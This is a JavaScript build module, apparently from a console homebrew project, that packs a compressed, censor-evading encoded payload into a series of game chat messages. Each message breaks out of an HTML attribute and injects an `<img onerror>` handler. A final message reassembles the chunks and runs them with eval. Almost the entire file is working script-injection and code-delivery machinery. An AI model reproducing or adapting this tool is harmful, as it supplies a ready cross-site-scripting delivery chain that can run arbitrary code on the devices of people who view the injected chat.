// The chat transport codec, shared by every entry point.
//
// Two builds need this and they used to carry separate copies that had already
// drifted apart: packages/userland/tools/compress.cjs (the ESP32 payload) and
// packages/installer/compress.js (the NRO and Linux entries). One module now.
//
//   terser -> deflateRaw -> base-25 -> <img/onerror> chat lines
//
// Why base-25 and not base64: the payload rides inside `..` in a quoted
// attribute of a chat message, and the game censors some characters. The
// alphabet is punctuation only (plus the digits 0 and 1, never adjacent), with
// zero letters, and no " $ & ' * / 2-9 < \ ` characters at all.
//
// Why blockwise: the original encoding treated the whole buffer as one big
// integer, so decoding cost grew quadratically in BigInt work. At 11.5 KB that
// measured ~166 ms on a desktop; the console's JS is far slower, and this runs
// on the critical path *before the first pixel*. Fixed-size blocks make the
// work linear: 1.4 ms here.
//
// Wire format:
//   * the byte stream is prefixed with its own length, big-endian uint32
//   * it is padded to a multiple of BLOCK and encoded BLOCK bytes at a time
//   * every block becomes exactly BLOCK_CHARS characters, padded with the
//     zero digit, so reading is a fixed stride with no separators

const zlib = require("zlib");

const MAX = 1000;
const PUNCT = "#%!()+,-.:;=>?@[]^_{|}~"; // 23 punctuation chars, no letters
const DIG = "01";                        // never two adjacent in the output

// 96 bytes -> 170 chars, the smallest output of the sizes measured, and one
// pass per block is short enough that the loop stays linear.
const BLOCK = 96;
const BLOCK_CHARS = Math.ceil(BLOCK * 8 / Math.log2(23));

// --- encode --------------------------------------------------------------

function encodeBlock(bytes, at) {
    let value = 0n;
    for (let i = 0; i < BLOCK; i++) value = value * 256n + BigInt(bytes[at + i]);

    const parts = [];
    let prevWasDigit = false;
    while (value > 0n) {
        const radix = prevWasDigit ? 23n : 25n;
        const digit = Number(value % radix);
        value /= radix;
        if (prevWasDigit) {
            parts.push(PUNCT[digit]);
            prevWasDigit = false;
        } else if (digit < 23) {
            parts.push(PUNCT[digit]);
        } else {
            parts.push(DIG[digit - 23]);
            prevWasDigit = true;
        }
    }
    while (parts.length < BLOCK_CHARS) parts.push(PUNCT[0]);
    if (parts.length > BLOCK_CHARS)
        throw new Error(`block encoded to ${parts.length} > ${BLOCK_CHARS} chars`);
    return parts.reverse().join("");
}

function encode(length, bytes) {
    const framed = new Array(length + 4);
    framed[0] = (length >>> 24) & 255;
    framed[1] = (length >>> 16) & 255;
    framed[2] = (length >>> 8) & 255;
    framed[3] = length & 255;
    for (let i = 0; i < length; i++) framed[i + 4] = bytes[i];
    while (framed.length % BLOCK) framed.push(0);

    let out = "";
    for (let i = 0; i < framed.length; i += BLOCK) out += encodeBlock(framed, i);
    return out;
}

// --- decode (runs on the console, inside the chat payload) ---------------

// Shipped as source text because it is minified into the payload armour. The
// block constants are substituted below so they live in exactly one place.
const DECODER_SRC = `
function b25(s){
var P="#%!()+,-.:;=>?@[]^_{|}~",D="01",O=[],off,i,c,d,q,m,x,y,n,blk,
CH=__BLOCK_CHARS__,BY=__BLOCK__;
for(off=0;off<s.length;off+=CH){
n=0n;q=0;y=1n;
for(i=off+CH-1;i>=off;i--){c=s[i];
if(q){d=P.indexOf(c);m=23n;q=0}
else{m=25n;x=D.indexOf(c);if(x<0)d=P.indexOf(c);else{d=23+x;q=1}}
n+=BigInt(d)*y;y*=m}
blk=new Array(BY);
for(i=BY-1;i>=0;i--){blk[i]=Number(n&255n);n>>=8n}
for(i=0;i<BY;i++)O.push(blk[i])}
var L=(O[0]<<24|O[1]<<16|O[2]<<8|O[3])>>>0;
return O.slice(4,4+L)}
function str(a){
var CHUNK=8192,parts=[],buf=[],i,c,n=a.length;
for(i=0;i<n;i++){
c=a[i];
if(c>223)c=(c&15)<<12|(a[++i]&63)<<6|a[++i]&63;
else if(c>191)c=(c&31)<<6|a[++i]&63;
buf.push(c);
if(buf.length===CHUNK){parts.push(String.fromCharCode.apply(null,buf));buf.length=0}
}
if(buf.length)parts.push(String.fromCharCode.apply(null,buf));
return parts.join('');
}
function inflate(src){
var p=0,out=[];
function bit(){if(p>>3>=src.length)throw'decode';var b=src[p>>3]>>(p&7)&1;p++;return b}
function take(n){var v=0,s=0;while(n--){v|=bit()<<s;s++}return v}
function huff(lens){
var max=0,i,c=0,count=[],next=[],map={};
for(i=0;i<lens.length;i++)if(lens[i]>max)max=lens[i];
for(i=0;i<=max;i++)count[i]=0;
for(i=0;i<lens.length;i++)count[lens[i]]++;
count[0]=0;
for(i=1;i<=max;i++){c=c+count[i-1]<<1;next[i]=c}
for(i=0;i<lens.length;i++)if(lens[i]){map[lens[i]*65536+next[lens[i]]]=i;next[lens[i]]++}
return function(){var code=0,len=0;do{code=code<<1|bit();len++}while(map[len*65536+code]===undefined&&len<=max);return map[len*65536+code]};
}
var LB=[3,4,5,6,7,8,9,10,11,13,15,17,19,23,27,31,35,43,51,59,67,83,99,115,131,163,195,227,258];
var LX=[0,0,0,0,0,0,0,0,1,1,1,1,2,2,2,2,3,3,3,3,4,4,4,4,5,5,5,5,0];
var DB=[1,2,3,4,5,7,9,13,17,25,33,49,65,97,129,193,257,385,513,769,1025,1537,2049,3073,4097,6145,8193,12289,16385,24577];
var DX=[0,0,0,0,1,1,2,2,3,3,4,4,5,5,6,6,7,7,8,8,9,9,10,10,11,11,12,12,13,13];
var ORD=[16,17,18,0,8,7,9,6,10,5,11,4,12,3,13,2,14,1,15],fix=null;
for(;;){
var last=take(1),type=take(2),lit,dis,i;
if(type==0){
p=p+7&-8;var n=src[p>>3]|src[p+8>>3]<<8;p+=32;
while(n--){out.push(src[p>>3]);p+=8}
}else{
if(type==1){
if(!fix){var a=[],b=[];for(i=0;i<288;i++)a[i]=i<144?8:i<256?9:i<280?7:8;for(i=0;i<32;i++)b[i]=5;fix=[huff(a),huff(b)]}
lit=fix[0];dis=fix[1];
}else{
var hlit=take(5)+257,hdist=take(5)+1,hclen=take(4)+4,cl=[];
for(i=0;i<19;i++)cl[i]=0;
for(i=0;i<hclen;i++)cl[ORD[i]]=take(3);
var ch=huff(cl),lens=[],total=hlit+hdist;
while(lens.length<total){
var s=ch();
if(s<16)lens.push(s);
else if(s==16){var r=3+take(2),prev=lens[lens.length-1];while(r--)lens.push(prev)}
else{var r=s==17?3+take(3):11+take(7);while(r--)lens.push(0)}
}
lit=huff(lens.slice(0,hlit));dis=huff(lens.slice(hlit));
}
for(;;){
var s=lit();
if(s<256){out.push(s);continue}
if(s==256)break;
s-=257;
var len=LB[s]+take(LX[s]),ds=dis(),dd=DB[ds]+take(DX[ds]),from=out.length-dd;
while(len--)out.push(out[from++]);
}
}
if(last)break;
}
return out;
}
window.run=function(s){var i=s.indexOf("*");if(i>-1)document.body.innerHTML="<pre>star@"+i+":"+s.slice(Math.max(0,i-5),i+6);else eval(str(inflate(b25(s))))};
`;

const DECODER_FILLED = DECODER_SRC
    .replace("__BLOCK_CHARS__", String(BLOCK_CHARS))
    .replace("__BLOCK__", String(BLOCK));

// Minified for the wire: the armour is a large share of the messages, and
// every line costs a chat round trip.
async function minifiedDecoder() {
    const { minify } = require("terser");
    const { code } = await minify(DECODER_FILLED,
        { ecma: 2020, compress: true, mangle: true });
    return code;
}

function armorCode(source) {
    // encodeURIComponent keeps the result inside the quoted string; a censor
    // hit can only ever land inside that string, never in live code.
    return encodeURIComponent(source)
        .replace(/'/g, "%27").replace(/\*/g, "%2A").replace(/%2C/g, ",");
}

// --- lines ---------------------------------------------------------------

function chunk(s, size) {
    const out = [];
    for (let i = 0; i < s.length; i += size) out.push(s.slice(i, i + size));
    return out;
}

function buildLines(armor, data) {
    let decChunks, dataChunks, total, width = 0;
    for (;;) {
        width++;
        const pad = "9".repeat(width);
        const overhead = `${pad}/${pad}"></div><img src=x onerror="p=window.p||[],p[${pad}]=` +
            "`x`\"><div class=\"";
        const size = MAX - overhead.length - 1;
        decChunks = chunk(armor, size);
        dataChunks = chunk(data, size);
        total = decChunks.length + dataChunks.length + 1;
        if (String(total).length <= width &&
            String(Math.max(decChunks.length, dataChunks.length) - 1).length <= width)
            break;
    }

    const firstData = decChunks.length + 1;
    const slot = (name, c, k, i) =>
        `${k}/${total}"></div><img src=x onerror="${name}=window.${name}||[],${name}[${i}]=\`${c}\`"><div class="`;

    return {
        lines: [
            ...decChunks.map((c, j) => slot("p", c, j + 1, j)),
            ...dataChunks.map((c, j) => slot("d", c, firstData + j, j)),
            // Finale: poll until both halves are complete, then eval the armour
            // and run the payload. run() gates on the star check. The t guard
            // keeps a re-fired chat list from stacking intervals.
            `${total}/${total}"></div><img src=x onerror="if(window.t)return;t=setInterval(()=>{` +
                `if((a=p.join('')).length>=${armor.length})` +
                `if((b=d.join('')).length>=${data.length}){` +
                `clearInterval(t);` +
                `try{eval(decodeURIComponent(a));run(b);}` +
                `catch(e){document.body.innerHTML=e.stack}` +
                `}},30)"><div class="`,
        ],
        decoderChunks: decChunks.length,
        dataChunks: dataChunks.length,
    };
}

// --- driver --------------------------------------------------------------

// Minify the JS, compress, encode, and cut into chat lines.
async function compress(source, { minify: doMinify = true } = {}) {
    let code = source;
    if (doMinify) {
        const { minify } = require("terser");
        ({ code } = await minify(source,
            { compress: true, mangle: true, module: true }));
    }

    const raw = zlib.deflateRawSync(code, { level: 9 });
    const data = encode(raw.length, raw);
    const armor = armorCode(await minifiedDecoder());
    const built = buildLines(armor, data);

    const longest = Math.max(...built.lines.map(line => line.length + 1));
    if (longest > MAX) throw new Error(`line is ${longest}B > ${MAX}B limit`);

    return {
        lines: built.lines,
        stats: {
            source: code.length,
            deflate: raw.length,
            data: data.length,
            armor: armor.length,
            decoderChunks: built.decoderChunks,
            dataChunks: built.dataChunks,
            longest,
        },
    };
}

module.exports = {
    MAX, BLOCK, BLOCK_CHARS, PUNCT, DIG,
    encode, encodeBlock, DECODER_FILLED, minifiedDecoder, armorCode,
    buildLines, compress,
};
